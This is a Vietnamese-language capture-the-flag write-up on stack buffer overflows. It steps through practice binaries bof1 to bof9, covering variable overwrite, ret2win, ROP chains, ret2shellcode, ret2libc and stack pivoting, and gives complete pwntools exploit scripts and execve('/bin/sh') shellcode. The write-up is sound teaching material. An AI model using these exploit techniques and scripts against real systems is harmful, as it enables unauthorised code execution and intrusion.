# 1.BOF 
- `Buffer Overflow` (BOF) là một lỗ hổng bộ nhớ (`memory corruption`) xảy ra khi chương trình ghi dữ liệu vượt quá ranh giới đã được cấp phát của một vùng nhớ đệm (buffer). Trong mảng khai thác lỗ hổng phần mềm (Pwn / Binary Exploitation), BOF thường được sử dụng để chiếm quyền điều khiển luồng thực thi (control flow) của chương trình.
## 1.1 Kiến trúc stack frame
Trên kiến trúc x86/x64, Stack phát triển từ địa chỉ cao xuống địa chỉ thấp. 1 stack frame điển hình bao gồm các thành phần sau  ( sắp xếp từ địa chỉ thấp đến cao):
- Biến cục bộ (`Local Variables / Buffer`): Vùng nhớ được cấp phát cho các biến khai báo bên trong hàm hiện tại.
- Saved Frame Pointer (`SFP / rbp / ebp`): Lưu giá trị thanh ghi `rbp/ebp` của hàm gọi trước đó, giúp khôi phục ngữ cảnh Stack sau khi hàm hiện tại kết thúc.( lưu lại stack frame của hàm gọi)
- Return Address (`RET / rip / eip`): Lưu địa chỉ của lệnh tiếp theo cần thực thi ngay sau khi hàm hiện tại trả về (thông qua lệnh ret).
![image](https://hackmd.io/_uploads/B1rmXRagGl.png)

## 1.2 Cơ chế gây lỗi 
Lỗi BOF xảy ra khi chương trình nhận dữ liệu đầu vào thông qua các hàm không thực hiện kiểm tra kích thước an toàn, ví dụ như gets(), strcpy(), sprintf(), hoặc cấu hình sai trong read().

Nếu một biến (buffer) được cấp phát bộ nhớ là 64 bytes, nhưng đầu vào được đẩy vào là 100 bytes, 36 bytes dư thừa sẽ không bị loại bỏ mà tiếp tục được ghi tràn lên các vùng nhớ liền kề có địa chỉ cao hơn trên Stack. Quá trình ghi đè tuần tự này sẽ làm thay đổi và phá hủy dữ liệu của SFP và RET.
# bof1
![image](https://hackmd.io/_uploads/H1XtWC6xfe.png)
Chương trình cấp phát biến buf có 16 bytes nhưng lại đọc đến 48 bytes , do đó dữ liệu sẽ đi tiếp khỏi buf và ghi đè lên `v5`, `v6`, `v7`.
Chương trình cần làm cả 3 biến trên khác 0 , mở shell.
Ta có sơ đồ stack
```cpp=
          ┌─────────────────────┐
rbp-0x30  │ buf[16]             │  16 byte đầu
          ├─────────────────────┤
rbp-0x20  │ v5 = c              │  8 byte tiếp theo
          ├─────────────────────┤
rbp-0x18  │ v6 = b              │  8 byte tiếp theo
          ├─────────────────────┤
rbp-0x10  │ v7 = a              │  8 byte tiếp theo
          ├─────────────────────┤
rbp-0x08  │ padding             │
rbp-0x04  │ v8 = số byte read   │
rbp       ├─────────────────────┤
          │ saved rbp           │
rbp+0x08  │ saved rip           │
          └─────────────────────┘
```
Để quan sát , ta sẽ dùng gdb 
![image](https://hackmd.io/_uploads/HkMOdA6eMl.png)
Đặt breakpoint ở ngay sau hàm read vừa được thực thi.
`b *main+92`, nhấn `r` , nhập 40 byte A : 
![image](https://hackmd.io/_uploads/HkEFK0TxGe.png)
Ta có thanh ghi `rbp` = ` 0x00007fffffffda90 `
=> `0x00007fffffffda60` = `[rbp-0x30]` 
=> Có thể thấy các biến buf chứa đầy các byte `A`.
- v5 (`[rbp-0x20]`): Tương đương địa chỉ: `0x00007fffffffda70` .
- v6 ( `[rbp-0x18]`), địa chỉ tương tương `0x00007fffffffda90`  - `0x18` = `0x00007fffffffda78`

Tương tự ta có 
```
c = v5 = 0x4141414141414141   khác 0
b = v6 = 0x4141414141414141   khác 0
a = v7 = 0x00000a4141414141   khác 0
```
=> thỏa mãn yêu cầu
# bof2
![image](https://hackmd.io/_uploads/B1HpWTCxfg.png)
Tương tự bài trên , nhưng yêu cầu các giá trị cụ thể cho v5, v6, v7.
Đầu tiên ta cần lấp đầy biến buf[16], rồi dùng `x/gx ` để tìm địa chỉ của các v5, v6,v7.
Ví dụ : 
![Screenshot 2026-06-04 155217](https://hackmd.io/_uploads/SJB5waAlzx.png)

Để tạo pattern dùng `creat pattern 0x40` , Lệnh `pattern search 0x7fffffffe050` tự động trích xuất giá trị tại địa chỉ đó (`0x6161616161616163`) và tìm kiếm nó trong chuỗi pattern ban đầu đã được tạo ra => Hiện offset 16 => chuỗi con `caaaaaaa` bắt đầu xuất hiện tại byte thứ 16
payload :
![image](https://hackmd.io/_uploads/HkiJPTRxMx.png)
Trong đó `p64` là Hàm lấy một giá trị số nguyên và chuyển đổi nó thành dạng nhị phân 8-byte thô.
# bof3
![image](https://hackmd.io/_uploads/SkUlRTRefg.png)
Buf có 32 byte nhưng nhận 48 byte => cho phép ghi đè bao gồm 8 bytes Saved RBP và 8 bytes Saved RIP), ở bài này ta sẽ cần nhảy đến hàm win
Ở đây mình gửi 48 bytes cho chương trình .
![image](https://hackmd.io/_uploads/SyUrjJybMx.png)
Sau lệnh `leave` (thực hiện hai thao tác: `mov rsp, rbp` và `pop rbp`), thanh ghi `rbp` bị ghi đè bởi 8 bytes :`0x6161616161616165` tại offset 40.
![image](https://hackmd.io/_uploads/Skiankk-fl.png)
```gdb=
gef➤  pattern search 0x00007fffffffdae8
[+] Searching for '6661616161616161'/'6161616161616166' with period=8
[+] Found at offset 40 (little-endian search) likely
gef➤
```
Sau đó tại lệnh `RET` (thực hiện thao tác: `pop rip`) (lấy giá trị tại đỉnh Stack `$rsp` đưa vào thanh ghi điều khiển luồng lệnh `$rip`) => ta sẽ ghi đè bằng địa chỉ hàm win
Payload:
![image](https://hackmd.io/_uploads/BJ8rpZ1bzx.png)
Trong đó:
- `exe =  ELF("./bof3")` : phân tích cấu trúc file elf
- `exe.sym['win'] + 5` : lấy địa chỉ cơ sở của hàm win + thêm 5 bytes (`Stack Alignment` (căn chỉnh Stack về biên 16-byte) nhằm ngăn chặn lỗi `SIGSEGV` do tập lệnh `SSE`).
## stack alignment 
Trên kiến trúc x86_64, Stack Alignment là quy tắc yêu cầu địa chỉ bộ nhớ chứa trong thanh ghi đỉnh stack ($rsp) phải được căn chỉnh theo biên 16-byte (16-byte boundary) trước khi thực hiện một lệnh gọi hàm (lệnh call).
Khi ta thực thi kỹ thuật `Ret2Win` để điều hướng luồng chương trình nhảy vào một hàm tự định nghĩa (ví dụ: hàm win), hàm này sau đó thường gọi tiếp các hàm thuộc thư viện chuẩn C `(glibc)` như `system()` hoặc `printf()`.
- Tập lệnh SIMD: Các phiên bản glibc hiện đại trên 64-bit sử dụng các bộ tập lệnh vector nâng cao (SSE/AVX) để tối ưu hóa hiệu suất.
- Lệnh xmm (movaps): Trong quá trình thực thi, glibc sử dụng các lệnh như movaps để di chuyển dữ liệu vào các thanh ghi 128-bit (XMM0, XMM1,...). Cấu trúc vi kiến trúc của CPU quy định ngặt nghèo rằng lệnh movaps chỉ hoạt động trên các địa chỉ bộ nhớ đã được căn chỉnh 16-byte.
- Lỗi phát sinh: Nếu `$rsp` không chia hết cho 16 (ví dụ: kết thúc bằng 0x...78 hoặc phép chia địa chỉ cho 16 có phần dư), CPU sẽ lập tức phát sinh ngoại lệ phần cứng (General Protection Fault), dẫn đến lỗi `Segmentation fault (SIGSEGV)` và làm sập chương trình.
##  Lí do gây sập.
- Sau khi khai thác tràn bộ đệm và ghi đè thành công `Return Address` (Saved RIP) bằng địa chỉ hàm win, lệnh ret được kích hoạt. Tại khoảnh khắc vừa bước vào hàm win, `$rsp` đang ở trạng thái chuẩn (chia hết cho 16).
- Tuy nhiên, mọi hàm khi được biên dịch thường bắt đầu bằng một chuỗi lệnh mở đầu (Function Prologue), điển hình là lệnh push rbp.
- Lệnh push rbp sẽ đẩy giá trị 8-byte của thanh ghi `$rbp` lên stack, khiến địa chỉ `$rsp` bị trừ đi 8 byte.
- Lúc này, $rsp từ trạng thái chia hết cho 16 bị lệch đi 8 byte (trở thành không chia hết cho 16). Khi hàm `win` tiếp tục gọi `system()`, lỗi crash sẽ xảy ra.  

Để khắc phục , ta sẽ bỏ qua lệnh push rbp, thanh ghi `$rsp` không bị trừ đi 8 bytes => shell thực hiện thành công.
# bof4
## ROPchain
ROP (Return-Oriented Programming) Chain là một kỹ thuật khai thác lỗ hổng bộ nhớ nâng cao, được sử dụng để vượt qua cơ chế bảo vệ bộ nhớ `NX` (Non-Executable Stack) hoặc `DEP` (Data Execution Prevention) bằng cách tái sử dụng tuần tự các đoạn mã thực thi hợp lệ đã có sẵn trong bộ nhớ chương trình.
Trong môi trường bị bảo vệ bởi bit NX, kẻ tấn công không thể chèn và thực thi mã độc (Shellcode) trực tiếp trên Stack. Thay vào đó, kỹ thuật ROP tận dụng các đoạn mã nhỏ nằm rải rác trong vùng không gian bộ nhớ có đặc quyền thực thi (như phân vùng .text của chương trình hoặc các thư viện động như libc).
- Các đoạn mã nhỏ này được gọi là Gadget.
- Về cấu trúc, Gadget bao gồm một vài lệnh Assembly cơ bản (như thiết lập thanh ghi, tính toán toán học) và bắt buộc phải kết thúc bằng lệnh ret (Return).
- Ví dụ về một Gadget phổ biến: pop rdi; ret hoặc mov rax, 0x3b; ret

Khởi nguồn của `ROP Chain` dựa vào bản chất cách CPU xử lý lệnh ret. Lệnh ret thực chất là thao tác `pop rip` - lấy giá trị 8-byte hiện hành tại đỉnh Stack (`rsp`) và nạp nó vào thanh ghi điều khiển luồng lệnh (`rip`).
Cấu trúc payload trên stack : bằng cách dùng bof, ta có thể  ghi đè lên địa chỉ trả về của hàm (Saved RIP). Phía sau vị trí đó, kẻ tấn công lấp đầy Stack bằng một chuỗi (chain) chứa chính xác địa chỉ bộ nhớ của các Gadget cần gọi, xen kẽ với các giá trị (tham số) tương ứng cho các Gadget đó.
## luyện tập
![image](https://hackmd.io/_uploads/HkL5Uz1-Mx.png)
Vì bài này không có hàm system , mục tiêu của ta là điều khiển luồng thực thi để gọi 1 `System Call`, , cụ thể là `execve("/bin/sh", NULL, NULL)` để mở một shell, trên  System V ABI trên kiến trúc `x86_64`, để thực thi `syscall execve`, cần thiết lập trạng thái các thanh ghi như sau:
```gdb=
$rax = 0x3b (Số hiệu của syscall execve).
$rdi = Địa chỉ bộ nhớ trỏ đến chuỗi ký tự "/bin/sh\x00".
$rsi = 0x0 (NULL).
$rdx = 0x0 (NULL).
Thực thi lệnh syscall
```
### Tìm các rop
Sử dụng lệnh vmmap để truy xuất Virtual Memory Space của file elf này để có thể xác định nơi chèn payload(Cần tìm nơi còn tĩnh và trống).
![image](https://hackmd.io/_uploads/r1-3aMyZzg.png)

![image](https://hackmd.io/_uploads/SyHmqM1ZGx.png)
check thấy có  `NX` ( Stack không có quyền thực thi (x). Do đó, kỹ thuật chèn Shellcode trực tiếp lên Stack bị vô hiệu hóa).
 Dùng `ROPgadget` để tìm các gadget để điều khiển thanh ghi `rdi`, `rsi`,`rdx`, `rax`.
 ![Screenshot 2026-06-04 231110](https://hackmd.io/_uploads/ryr2QXkZGe.png)
![Screenshot 2026-06-04 231023](https://hackmd.io/_uploads/SkHhmXyWMe.png)
![image](https://hackmd.io/_uploads/SkIkNXkbMg.png)
ta sẽ cần xem xét xem nên chọn cái nào
![image](https://hackmd.io/_uploads/rk5AVmk-ze.png)
Sau khi phân tích , ta không có chuỗi `/bin/sh` không có sẵn, Ta cần tìm 1 vùng nhớ tĩnh có quyền đọc ghi, ta sẽ dùng ở đây :
![image](https://hackmd.io/_uploads/S1Olv7yZzg.png)
![image](https://hackmd.io/_uploads/HJhLwm1-Mx.png)
Lệnh `x/50xg 0x0000000000406000` : lệnh này sẽ in ra 50 giá trị bắt đầu từ địa chỉ bộ nhớ `0x0000000000406000`.
![image](https://hackmd.io/_uploads/H1oqwQybfl.png)
=> chọn `0x406c80` làm nơi để chuỗi.
Tiếp theo ta cần tính số byte để ghi đè lên `saved_rip`, gửi `0x200` byte rồi lấy offset
 ![image](https://hackmd.io/_uploads/BynKuXJWGg.png)
vậy nó ở offset 88.

## payload
Đến đây thì ta đã có đủ các ROP rồi , ta sẽ dùng rdi để trỏ  vào cái  vùng nhớ trống kia để chứa chuỗi.
Cuối cùng là set up giá trị cho các thanh ghi để thực thi `execve("/bin/sh", 0 ,0)`.
Giải thích lí do tại sao lệnh `p64(pop_rdi) + p64(rw_section)` nó là khiến` rdi = rw_section` : 
- Lệnh pop rdi sẽ lấy 8 byte hiện tại ở đỉnh ngăn xếp (stack) nạp vào thanh ghi rdi,.
- Sau khi thực thi pop, thanh ghi rsp (Stack Pointer) tự động tịnh tiến thêm 8 bytes, trỏ đến giá trị tiếp theo.
- Thanh ghi rip (Instruction Pointer - con trỏ lệnh) chỉ bị thay đổi giá trị khi CPU thực thi lệnh ret. Bản chất của lệnh ret là pop rip, tức là lấy 8 byte hiện tại ở đỉnh stack nạp vào rip để xác định lệnh tiếp theo cần chạy.
```python=
#! /usr/bin/python3

from pwn import *

exe = ELF("./bof4", checksec = False)
p = process('./bof4')

pop_rdi = 0x000000000040220e
pop_rsi = 0x00000000004015ae
pop_rdx = 0x00000000004043e4
pop_rax = 0x0000000000401001
syscall = 0x000000000040132e
rw_section = 0x406c80
# system("/bin/sh")
# execve("/bin/sh",0 ,0 )
payload = b'A' * 88
payload += p64(pop_rdi) + p64(rw_section)
payload += p64(exe.sym['gets'])  # nhap vao chuoi /bin/sh 

# thuc thi lai ham main
# payload += p64(exe.sym['main']) 
# p.sendlineafter(b'something: ', payload)
# thuc thi lệnh execve("/bin/sh",0 ,0 )
payload += p64(pop_rdi) + p64(rw_section) # sửa lại thanh ghi rdi trỏ đến chuỗi 
payload += p64(pop_rsi) + p64(0)
payload += p64(pop_rdx) + p64(0)
payload += b'B' * 0x28          # trong chương trình có đoạn add rsp, 0x28 : cần cho nó nhảy qua cái này
payload += p64(pop_rax) + p64(0x3b)
payload += p64(syscall)

input()
p.sendlineafter(b'something: ', payload)

p.sendline(b'/bin/sh')


p.interactive()
```

# bof5 ( ret2shellcode không leak )
![image](https://hackmd.io/_uploads/rk9Xa0CbMg.png)
![image](https://hackmd.io/_uploads/rkDlAR0-Gx.png)
Check sec trước, ta thấy có bit NX tắt => stack thực thi được.
![image](https://hackmd.io/_uploads/By1r_RC-fl.png)
![image](https://hackmd.io/_uploads/HyIru0R-Gl.png)
Ở cái `buf` đầu , `buf` truyền vào chỉ được cấp phát 80 bytes , ctrinh đọc đúng 80 bytes nên không có lỗi.
Còn cái `buf_1` có lỗi bof.
`return buf_1;` : Ta thấy khi hàm run() này kết thúc, giá trị trả về của nó sẽ được lưu vào `rax`.
Mà nó là là `buf`, => `rax` = địa chỉ `buf`.
Vậy nếu ta nhập shellcode vào `buf`, thì sau khi `run()` chuẩn bị return: thì RAX trỏ tới shellcode.
Nhưng do không biết địa chỉ stack cụ thể , ta sẽ cần tìm 1 gadget `call rax` hay `jmp rax` rồi ghi đè lên `Saved_RIP`.
Payload của ta sẽ như sau:
- lần 1 nhập biến `buf` : nhập vào shellcode.
- Lần 2 làm bof `'A' * offset + p64(call_rax)`.
Lệnh này liệt kê các phân đoạn bộ nhớ (memory segments) mà hệ điều hành đã cấp phát cho tiến trình.
Ở đây offset sẽ là 536 bytes, vì chương trình còn có thêm 1 biến local int v3 = > 524 + 4 + 8(saved rbp) = 536 
```
1. buf chứa shellcode
2. run() return buf
3. RAX = &v4
4. saved RIP bị ghi đè thành call_rax
5. ret nhảy tới call rax
6. call rax nhảy tới &v4
7. shellcode chạy
8. có shell
```
=> Đây gọi là ret2shellcode không leak : không leak địa chỉ stack mà dùng rax thực thi shellcode

```gdb=
section .text
    global _start

_start:
    mov rax, 0x3b    # execve 
    mov rdi, 29400045130965551 # đưa chuỗi /bin/sh
    push rdi    # đẩy chuỗi lên stack
    mov rdi, rsp  # rsp đang trỏ đến vị trí chuỗi /bin/sh
    xor rsi, rsi 
    xor rdx, rdx

    syscall
```
## payload
```python=
#!/usrbin/python3

from pwn import *
from binascii import hexlify
context.binary = exe = ELF("./bof5", checksec = False)

p = process()

shellcode = asm(
    '''
    mov rax, 0x3b    
    mov rdi, 29400045130965551 
    push rdi    
    mov rdi, rsp 
    xor rsi, rsi 
    xor rdx, rdx

    syscall
    ''', arch = 'amd64')
 #print(hexlify(shellcode))
call_rax = 0x0000000000401014

input()
p.sendafter(b'> ', shellcode)
p.sendafter(b'> ', b'A' * 536 + p64(call_rax))
p.interactive()
```
# bof6 : Buffer Overflow - ret2shellcode cần leak
## cách bước làm 
1. Chèn Shellcode: Đưa đoạn mã nhị phân (thường dùng để mở một shell như /bin/sh) vào vùng nhớ stack hoặc một vùng nhớ hợp lệ.
2. Xác định địa chỉ: Tìm chính xác địa chỉ trong bộ nhớ nơi shellcode được lưu trữ.
3. Ghi đè địa chỉ trả về: Sửa đổi địa chỉ trả về của hàm hiện tại thành địa chỉ của shellcode.
4. Thực thi: Khi hàm kết thúc, thay vì quay lại vị trí gọi hàm ban đầu, chương trình sẽ nhảy thẳng vào shellcode và thực thi lệnh của kẻ tấn công.
## Phân tích
![Screenshot 2026-06-18 214024](https://hackmd.io/_uploads/BkKOmFWfMg.png)
![image](https://hackmd.io/_uploads/HkM_QtWzfl.png)
Ở đây ta có hàm read, hàm này khi nhận dữ liệu đầu vào sẽ không tự động chèn thêm byte null ở cuối, Khi chương trình gọi hàm print để xuất dữ liệu ta vừa nhập ra màn hình, hàm in này sẽ đọc liên tục các byte trong bộ nhớ và chỉ dừng lại khi nó vấp phải một ký tự null byte.
Nếu ta tính toán và nhập vào một lượng dữ liệu có độ dài vừa đủ để lấp đầy bộ đệm và chạm sát đến vùng nhớ đang chứa một địa chỉ quan trọng (chẳng hạn như địa chỉ Stack), lúc này giữa chuỗi của bạn và địa chỉ đó sẽ không có ký tự null byte nào để ngăn cách => Kết quả là, khi chương trình in chuỗi ta nhập, nó sẽ in tràn qua ranh giới và in luôn cả dữ liệu liền kề phía sau (chính là địa chỉ bộ nhớ cần tìm)
![image](https://hackmd.io/_uploads/SJ9YQtZGGx.png)
Có lỗi bof.
![image](https://hackmd.io/_uploads/H19iTFWGze.png)
Checksec thấy có bit NX tắt => địa chỉ stack thực thi được.
### leak stack address
Ta sẽ dùng hàm `get_name` để leak địa chỉ stack nằm ở `saved_rbp`.
 ![image](https://hackmd.io/_uploads/rJENmiWfMx.png)
Ở đây, ta nhập 0x50 byte để gây tràn hàm read để nó in ra `saved_rbp`
![image](https://hackmd.io/_uploads/HJCaPYGzMx.png)
Ở đây ta thấy 1 dãy 6 byte (50 e7  b1 d6 fc 7f)sau chuỗi A ta nhập. , đây chính là địa chỉ của `saved_rbp` , để nó hiện địa chỉ ta sẽ dùng pwntools `stack_leak = u64(p.recv(6) + b'\x00\x00')`.
### Nhập shellcode
Sau khi đã biết stack address, ta sẽ nhập shellcode vào stack, tương tự bof5 ta có :
```python=
shellcode = asm(
    '''
    mov rbx,  29400045130965551
    push rbx

    mov rdi , rsp # đưa con trỏ trỏ đến /bin/sh
    xor rsi , rsi
    xor rdx, rdx
    mov rax, 0x3b
    syscall
    ''', arch  = 'amd64')
```
Tiếp đến ta sẽ dùng `ljust` để chèn thêm byte rác vào cho đủ độ dài để chạm tới `saved_rip` , ở đây là 520, vì 512(byte buffer) + 8( saved_rbp).
Tiếp đến chèn cái `saved_rip` bằng địa chỉ stack vừa leak được, do địa chỉ `saved_rbp` nằm ở vị trí cao hơn so với so với chỗ bắt đầu của shellcode.
Đặt breakpoint sau hàm read thứ 2, ta có :
![image](https://hackmd.io/_uploads/H19zEqMfze.png)
Ở đây `0x00007ffebd243e40` chính là địa chỉ của shellcodxe, còn `0x00007ffebd243e40` là địa chỉ stack `saved_rbp` leak được => Làm phép trừ đơn giản , ta có offset `0x220`
Payload:
```python=
from pwn import *
from binascii import hexlify
context.binary = exe = ELF("./bof6", checksec = False)
p = process()


### stage 1:  leak stack address
p.sendlineafter(b'> ', b'1')
p.sendafter(b'> ', b'A' *0x50)
p.recvuntil(b'A'*0x50)
stack_leak = u64(p.recv(6) + b'\x00\x00')
log.info("Stack leak: " + hex(stack_leak))

input()
### Stage 2 : điều khiển saved rip hàm nào thì nhập shellcode vào hàm đó
shellcode = asm(
    '''
    mov rbx,  29400045130965551
    push rbx

    mov rdi , rsp # đưa con trỏ trỏ đến /bin/sh
    xor rsi , rsi
    xor rdx, rdx
    mov rax, 0x3b
    syscall
    ''', arch  = 'amd64')
payload = shellcode
payload = payload.ljust(520)
payload +=p64(stack_leak -0x220)
p.sendlineafter(b'> ', b'2')
p.sendafter(b'> ', payload)
p.interactive()

```
Tổng kết :  khi chạy chương trình muốn ret2shellcode, thì cần ghi lên stack shellcode, nhưng do không biết địa chỉ ở đâu , (nó động) nên cần 1 mốc , ở đây là `saved_rbp`.

# bof7 :Buffer Overflow - ret2libc
## 1 số khái niệm : 
 - `Libc` (short for C standard library) là thư viện tiêu chuẩn của ngôn ngữ lập trình C. Nó chứa rất nhiều hàm cơ bản như: printf, scanf, fgets, malloc, free, ... Đặc biệt có các hàm hệ thống như system, exit, read, write, ...
Trong hệ thống Linux, một trong những phiên bản phổ biến của libc là glibc. Thư viện này nằm trong mỗi chương trình C khi biên dịch, và thường được ánh xạ vào bộ nhớ ở một địa chỉ cụ thể khi chương trình chạy.
- PLT (Procedure Linkage Table) và GOT (Global Offset Table):
    - `PLT`: Là một phân đoạn mã (code segment) đóng vai trò làm `trampoline` để gọi các hàm từ thư viện liên kết động (`shared library/libc`).
    - `GOT`: Là phân đoạn dữ liệu (data segment) chứa địa chỉ thực tế của các hàm thư viện trong bộ nhớ sau khi được `dynamic linker` phân giải. Khi gọi một hàm (ví dụ: puts), luồng lệnh nhảy vào `PLT`, sau đó `PLT` sẽ đọc địa chỉ tương ứng được lưu trong `GOT` để chuyển hướng thực thi tới mã thực sự của hàm đó.
Ví dụ :
![image](https://hackmd.io/_uploads/SJ2Q1PyQfg.png)
Ta thấy địa chỉ `0x403fd8` là của hàm `puts` trong `GOT` và nó chứa địa chỉ `0x7ffff7e3e960` (Nó chính là địa chỉ không gian bộ nhớ thực tế nơi mã lệnh của hàm `puts` đang thực thi bên trong thư viện `libc`).
```
gef➤  x/xg 0x403fd8
0x403fd8 <puts@got.plt>:        0x00007ffff7e3e960
```
Còn `PlT` sẽ thực thi hàm trong GOT
Tóm gọn lại : 
–> `Global offset table`: Bảng lưu trữ địa chỉ thực của các hàm từ `libc`.
-> `Procedure Linkage Table`: Mã trung gian để gọi các hàm được chứa trong `GOT`.
- `ASLR` (Address Space Layout Randomization) & Libc Base: Địa chỉ tải của thư viện `libc` vào bộ nhớ sẽ thay đổi ngẫu nhiên ở mỗi lần chạy (ASLR). Tuy nhiên, khoảng cách tương đối (offset) giữa các hàm bên trong cùng một phiên bản libc là cố định. Địa chỉ cơ sở (`Libc base`) là địa chỉ bắt đầu của `libc` trong bộ nhớ.
- `ret2libc`: Kỹ thuật lợi dụng các hàm có sẵn trong thư viện chuẩn C (libc), cụ thể là hàm system(), để thực thi lệnh hệ thống khi phân đoạn stack không có quyền thực thi (NX bit enabled).
- 1 chút kiến thức nho nhỏ nữa là khi Full RELRO: bảng `GOT` được bảo vệ chỉ có thể `read_only` –> không thể overwrite GOT.
## challenge 
![image](https://hackmd.io/_uploads/S164OUyXMl.png)
Ở đây ta có lỗi bof, đồng thời không có hàm nào có thể tạo shell , mục tiêu lúc này là ép chương trình gọi hàm có sẵn trong thư viện C, thường là: `system("/bin/sh")`.
Hàm `puts` sẽ nhận 1 tham số duy nhất là địa chỉ của chuỗi cần in và địa chỉ đó lưu tại `rdi`.
![image](https://hackmd.io/_uploads/HkZrtUJXMe.png)
Dùng pattern create và pattern search , ta tìm số byte cần để ghi đè `saved_rip`.
Ta sẽ tìm cách leak địa chỉ libc , từ địa chỉ libc thì ta sẽ lấy được địa chỉ của hàm `system` với mục tiêu là thực hiện `system("/bin/sh")`.
Như đã phân tích `got` và `pld` phía trên, địa chỉ của `puts` trong GOT là cố định trong binary nên nếu ta đưa địa chỉ này vào thanh ghi `rdi` ( arg 1) , rồi thực thi `puts@plt` thì sẽ lấy được địa chỉ thực thi của puts .
Ta sẽ dùng ROP để tìm 1 gadget truyền rdi.
=> Tóm lại bài này sẽ dùng hàm `puts` , truyền `got` của `puts` rồi in ra `pld` ( địa chỉ của hàm `puts`) rồi tính ra libc base rồi thực thi `/bin/sh`.
```
 Vì binary có hàm puts@plt và có ô puts@got, ta gọi puts@plt với tham số là địa chỉ puts@got.

puts@got là một ô nhớ trong GOT, bên trong ô này chứa địa chỉ thật của puts trong libc tại runtime. Vì vậy gọi puts(puts@got) sẽ in ra địa chỉ thật của puts.

```
![image](https://hackmd.io/_uploads/BkQD7DJXMl.png)
Như vậy ta có payload : 
```python=
pop_rdi = 0x0000000000401263

payload = b"A" *88
payload += p64(pop_rdi) + p64(exe.got['puts'])
payload += p64(exe.plt['puts'])
```
Kết quả nhận được
![image](https://hackmd.io/_uploads/B1ahUwkXze.png)
Ở đây phần 6 byte nhận được kia chính là địa chỉ của hàm `puts` , tuy nhiên chương trình lại kết thúc luôn nên ta sẽ nhảy lại vào hàm main để nó thực thi tiếp.
`payload += p64(exe.sym['main'])`
![image](https://hackmd.io/_uploads/BkoRwvk7Ge.png)
Như vậy ta vừa leak được địa chỉ vừa thực thi lại chương trình 1 lần nữa.
Trong thực tế thì libc của mình sẽ khác với libc thực tế của server, cùng 1 libc thì 3 kí tự cuối của leak_libc sẽ như nhau.
Ví dụ , chạy trên máy mình sẽ luôn trả về 
```
# 0x77c8564cb960
# 0x785d76765960
```
3 kí tự sẽ y hệ nhau là `960`.
![image](https://hackmd.io/_uploads/ryIqiP1XGl.png)
Còn trên server sẽ là `3a0` .
Ta sẽ tìm libc của server bằng trang `https://libc.rip/`
![image](https://hackmd.io/_uploads/SJTEnw17Mx.png)
Ta có 1  list các `libc` khả thi, ta phải thử mọi trường hợp.
![image](https://hackmd.io/_uploads/HJ3z_d1mMg.png)
Tại về, và chạy pwninit.
Ta có file chal đã được patch.
![image](https://hackmd.io/_uploads/HyZzTd1Xfg.png)
Khi đã có địa chỉ libc, ta sẽ tính địa chỉ base, địa chỉ nhỏ nhất
![image](https://hackmd.io/_uploads/HyTwNK17Ml.png)
Lấy địa chỉ puts runtime -  base , ta ra được offset 
![image](https://hackmd.io/_uploads/rJBrSKkmGx.png)
Có nghĩa là : `libc.address = libc_leak - libc.sym['puts']`
```
 [Địa chỉ Libc Base] = [Địa chỉ thực của puts (Runtime)] - [Offset của puts (Tĩnh)]
```
Bằng cách lấy địa chỉ bị rò rỉ của hàm puts ở thời điểm chạy trừ đi offset tĩnh của chính nó, ta xác định được chính xác vị trí bắt đầu của thư viện libc.
![image](https://hackmd.io/_uploads/SkNQiKJXMg.png)
Do libc có địa chỉ `/bin/sh` rồi nên không cần phải 1 hàm để nhập rồi tạo shell
### Script
```python=
from pwn import * 

exe = ELF('./bof7_patched', checksec = False)
libc = ELF('./libc6-amd64_2.31-0ubuntu9.1_i386.so', checksec = False)
# p = process(exe.path)
p = remote('127.0.0.1', 9993)

# GOT : nơi chứa địa chỉ các hàm của libc
# PLT : Hàm thực thi các hàm trong GOT  

pop_rdi = 0x0000000000401263
payload = b"A" *88
payload += p64(pop_rdi) + p64(exe.got['puts'])
payload += p64(exe.plt['puts'])
payload += p64(exe.sym['main'])  # chạy lại hàm main
p.sendafter(b'Say something: \n', payload)
libc_leak = u64(p.recv(6) + b'\x00\x00') # nhận 6 byte leaks
libc.address = libc_leak - libc.sym['puts']
log.info("Libc leak :" + hex(libc_leak))
log.info("Libc base :" + hex(libc.address))
 
### stage 2 : get shell 
payload = b"A" *88
payload += p64(pop_rdi) + p64( next(libc.search(b'/bin/sh'))) # Truyền tham số cho system
payload += p64(libc.sym['system'])
p.sendafter(b'Say something: \n', payload)

# system("/bin/sh")
p.interactive()
```
Cái `next(libc.search(b'/bin/sh'))` : Tìm kiếm vị trí bộ nhớ chứa chuỗi byte `"/bin/sh\x00"` bên trong thư viện libc và đưa địa chỉ này vào Stack.
![image](https://hackmd.io/_uploads/Hyzj6FJ7Gl.png)
## bof8: Stack pivot chuyển hướng luồng thực thi
Kỹ thuật này sẽ thay đổi `rsp/rbp` để trỏ tới vùng nhớ mà mình mong muốn.
Đây sẽ là bài sẽ chuyển luồng thực thi bằng ghi đè `rbp`.
![image](https://hackmd.io/_uploads/r1sVGw74zl.png)
![image](https://hackmd.io/_uploads/H1_3eDXEGg.png)
Debug nhập 40 bytes thì ta thấy `rbp/rsi` bị thay đổi thay vì `rip`.
![image](https://hackmd.io/_uploads/ryYTlDQ4fe.png)
![image](https://hackmd.io/_uploads/SJf9ED7Vzx.png)

Do rbp không hợp lệ nên sẽ gây lỗi `SIGBUS`
![image](https://hackmd.io/_uploads/B1Ndmw7EGe.png)
Ý tưởng chính của bài này sẽ là Overwrite tới `save_rbp`, chuyển hướng stack tới địa chỉ hàm `win`
![image](https://hackmd.io/_uploads/HJlzFwXVfg.png)
Ta sẽ cần tìm 1 địa chỉ để giúp chương trình thực thi tiếp mà không bị lỗi như trên .
Lí do ghi đè rbp sẽ khiến trạng thái stack  thay đổi là do lệnh `leave ret` ở cuối (bản chất là 2 lệnh: mov rsp, rbp và pop rbp), do ta đã bof để ghi đè `rbp` nên khi nhảy lại hàm main , nó sẽ đọc giá trị mà `rbp` vừa ghi đè.
![image](https://hackmd.io/_uploads/rycWMK7Efe.png)
cái `401366`  kia chính là địa chỉ hàm `win` .
![image](https://hackmd.io/_uploads/rJprGKX4Mx.png)
### script
```python=
from pwn import *

context.binary = exe = ELF('./bof8', checksec = False)
p = process(exe.path)

input()
p.sendlineafter(b'> ', b'1')

payload  = b'A' * 32
payload += p64(0x0000000000404848)  
p.sendafter(b'> ', payload)


p.sendlineafter(b'> ', b'3')
p.interactive()
```
# bof9: Buffer Overflow - Stack pivot thay đổi biến
![image](https://hackmd.io/_uploads/ByYF0dVVzx.png)
![image](https://hackmd.io/_uploads/rJw0-tNNzl.png)
Ta thấy ở đây có lỗi bof.
